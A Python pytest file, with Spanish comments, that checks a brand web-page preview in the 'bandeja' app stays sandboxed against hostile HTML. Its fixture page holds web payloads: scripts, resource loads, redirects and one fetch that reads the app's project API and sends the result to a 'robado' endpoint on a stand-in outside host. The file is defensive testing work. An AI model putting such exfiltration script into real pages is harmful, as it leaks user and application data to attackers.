"""La vista de la página web de una marca, atacada: un HTML hostil servido por su ruta (saltándose
la limpieza) no sale a internet, no ejecuta nada ni lee la app.

Playwright para Node (`PLAYWRIGHT_NODE`); sin él, se salta."""

import asyncio
import threading
from collections.abc import Iterator
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

import pytest
from navegador import carpeta_capturas, guion, requiere_playwright, servidor
from test_proyecto_marca import COLORES, Pintor, _ficha, _listo
from test_web_bienvenida_navegador import _preparar

from bandeja.extensiones import registro_de
from bandeja.proyecto_nuevo import web_marca
from bandeja.proyecto_nuevo.hablado import Borrador

pytestmark = requiere_playwright


@pytest.fixture
def fuera() -> Iterator[tuple[str, list[str]]]:
    """Una «internet» que apunta quién llama."""
    llamadas: list[str] = []

    class Apunta(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            llamadas.append(self.path)
            self.send_response(200)
            self.end_headers()

        do_POST = do_GET

        def log_message(self, *_: Any) -> None:
            pass

    s = ThreadingHTTPServer(("127.0.0.1", 0), Apunta)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{s.server_port}", llamadas
    s.shutdown()


def _hostil(f: str) -> str:
    return f"""<!doctype html><html><head>
<meta http-equiv="refresh" content="1;url={f}/refresh">
<link rel="stylesheet" href="{f}/hoja.css"><link rel="preload" as="image" href="{f}/preload">
<style>@import "{f}/import.css"; @font-face{{font-family:x;src:url({f}/letra)}}
body{{background:url({f}/fondo);font-family:x}}</style></head><body>
<h1>quieta</h1>
<script>document.querySelector("h1").textContent="corre";fetch("{f}/script");
fetch("/api/proyecto-nuevo").then(r=>r.text()).then(t=>fetch("{f}/robado?"+t));
top.location="{f}/top"</script>
<img src="{f}/img" onerror="fetch('{f}/onerror')"><img src="/api/proyecto-nuevo/logo">
<iframe src="{f}/marco"></iframe><object data="{f}/objeto"></object><embed src="{f}/embed">
<svg><image href="{f}/svg" width="9" height="9"/></svg>
<a id="enlace" href="{f}/enlace">enlace</a>
<a id="arriba" href="{f}/arriba" target="_top">arriba</a>
<a id="nueva" href="{f}/nueva" target="_blank">nueva</a>
<form action="{f}/formulario" method="post"><button id="enviar">enviar</button></form>
</body></html>"""


def test_un_html_hostil_no_sale_ni_toca_la_app(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, fuera: tuple[str, list[str]]
) -> None:
    url_fuera, llamadas = fuera
    cfg, ruta, store, _ = _preparar(tmp_path, monkeypatch, "es")
    modelo = Pintor(_ficha(COLORES))
    motor = Borrador(store, cfg, modelo, ruta)

    async def preparar() -> None:
        bid = await _listo(motor)
        motor.marca(bid, "crear")
        await motor.esperar_marca()

    asyncio.run(preparar())
    monkeypatch.setattr(web_marca, "montar", lambda *_: _hostil(url_fuera).encode())
    with servidor(tmp_path, store, modelo, registro_de(cfg), cfg=cfg, config_ruta=ruta) as url:
        res = guion("pagina_navegador.js", url, carpeta_capturas(tmp_path), timeout=90)
    assert llamadas == []
    assert res["deDentro"] == []
    assert res["script"] == res["sola"] == "quieta" and res["ventanas"] <= 1
    assert res["sigue"] == [True, 1]
